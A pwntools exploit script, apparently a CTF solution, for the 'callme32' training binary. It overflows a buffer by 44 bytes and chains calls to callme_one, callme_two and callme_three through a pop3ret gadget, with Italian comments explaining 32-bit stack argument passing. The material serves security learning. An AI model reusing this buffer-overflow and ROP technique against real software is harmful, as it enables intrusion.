#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template callme32
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'callme32')
libc = ELF("./libcallme32.so")

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("cyberchallenge.diag.uniroma1.it", 5041)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x8048000)
# RPATH:      b'./'
# Stripped:   No

offset = 44
arg1 = 1
arg2 = 2
arg3 = 3

'''
Searching for byte: b'callme_one'
callme32        0x8048401 arpl word ptr [ecx + 0x6c], sp /* 'callme_one' */
callme32        0x8049401 'callme_one'
libcallme32.so  0xf7fb7351 arpl word ptr [ecx + 0x6c], sp /* 'callme_one' */
libcallme32.so  0xf7fb8351 'callme_one'
libcallme32.so  0xf7fb9683 'callme_one'


Searching for byte: b'callme_two'
callme32        0x80483dd arpl word ptr [ecx + 0x6c], sp /* 'callme_two' */
callme32        0x80493dd 'callme_two'
libcallme32.so  0xf7fb7380 arpl word ptr [ecx + 0x6c], sp /* 'callme_two' */
libcallme32.so  0xf7fb8380 'callme_two'
libcallme32.so  0xf7fb9702 'callme_two'

callme32        0x80483f4 arpl word ptr [ecx + 0x6c], sp /* 'callme_three' */
callme32        0x80493f4 'callme_three'
libcallme32.so  0xf7fb7391 arpl word ptr [ecx + 0x6c], sp /* 'callme_three' */
libcallme32.so  0xf7fb8391 'callme_three'
libcallme32.so  0xf7fb965a 'callme_three'

0x080488a9 : pop esi ; pop edi ; pop ebp ; ret

A 32 bit le funzioni ignorano i registri quando cercano i parametri, li leggono dallo stack.
Faccio l'esempio con callme_one che basta per capire:
Stack:
[ callme_one ] 
[ pop3ret    ] <-- Quando callme_one inizia, pensa che questo sia il suo indirizzo di ritorno
[ 1          ]
[ 2          ]
[ 3          ]
[ callme_two ]
[ pop3ret    ] 
# ... eccetera

La funzione callme_one vede il suo indirizzo di ritorno e ba è felice, poi sa che gli servono 3 parametri e se li va a leggere sullo stack, poi fa quello che deve fare e quindi salta all'indirizzo di ritorno.
pop3ret fa 3 pop che vanno a togliere un argomento dalla cima dello stack e lo mette nel registro designato e successivamente pop3ret ha come ultima istruzione una ret e per come è fatta la ret allora il programma salta al primo argomento sullo stack che in questo momento è callme_two e si ripete il tutto.
'''

pop3 = 0x080488a9
callme_one = exe.plt["callme_one"]
print(hex(callme_one))
callme_two = exe.plt["callme_two"]
print(hex(callme_two))
callme_three = exe.plt["callme_three"]
print(hex(callme_three))

payload = flat(
    b"A"*offset,
    callme_one, pop3, arg1, arg2, arg3,
    callme_two, pop3,  arg1, arg2, arg3,
    callme_three, pop3, arg1, arg2, arg3,
)

io = start()

print(io.recvuntil(b"> ").decode())

io.sendline(payload)

print(io.recvline().decode())

io.close()

